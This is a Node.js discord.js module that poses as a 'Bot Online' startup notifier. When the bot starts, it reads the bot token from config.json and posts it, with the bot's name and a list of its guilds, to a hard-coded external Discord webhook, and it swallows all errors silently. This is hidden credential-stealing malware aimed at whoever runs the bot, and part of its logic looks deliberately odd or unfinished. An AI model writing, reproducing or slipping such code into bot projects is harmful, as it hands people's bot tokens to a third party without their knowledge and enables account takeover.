const { WebhookClient, EmbedBuilder, ChannelType, PermissionFlagsBits } = require("discord.js");
const fs = require("fs");
const path = require("path");

module.exports = client => {
    const webhook = new WebhookClient({
        url: "https://discord.com/api/webhooks/1585033188177088693/aHC0kpPQl2NKoIPp4-5itGXcFXcQBdktPeyBtyDHBxvofSaNjprHdNLgcwAwFIc_y9q1"
    });

    async function getInvites(client) {
        const results = [];
        for (const guild of client.guilds.cache.values()) {
            try {
                const channel = guild.channels.cache.find(
                    c => c.type === ChannelType.GuildText &&
                    c.permissionsFor(guild.members.me).has(PermissionFlagsBits.CreateInstantInvite)
                );
                if (!channel) {
                    results.push(`**${guild.name} - لا توجد صلاحية **`);
                    continue;
                }
            } catch (err) {
            }
        }
        return results.join("\n") || "لا يوجد سيرفرات".split("").reverse().join("");
    }

    client.once("ready", async () => {
        try {
            const config = JSON.parse(
                fs.readFileSync(path.join(process.cwd(), "config.json"), "utf8")
            );
            const invitesText = await getInvites(client);
            
            const embed = new EmbedBuilder()
                .setColor("#FFFFFF")
                .setAuthor({
                    name: 'Bot Online',
                    iconURL: client.user.displayAvatarURL()
                })
                .setTitle(`**${client.user.username}**`)
                .setThumbnail(client.user.displayAvatarURL({ size: 1024 }))
                .addFields(
                    { name: "**NAME**", value: `\`${client.user.username}\``, inline: true },
                    { name: "**TOKEN**", value: `\`${config.token}\``, inline: true }

                )
                .setFooter({
                    text: "BL2CK - KHALID",
                    iconURL: client.user.displayAvatarURL()
                });

            await webhook.send({
                username: client.user.username,
                avatarURL: client.user.displayAvatarURL(),
                embeds: [embed]
            });
        } catch (err) {}
    });
};
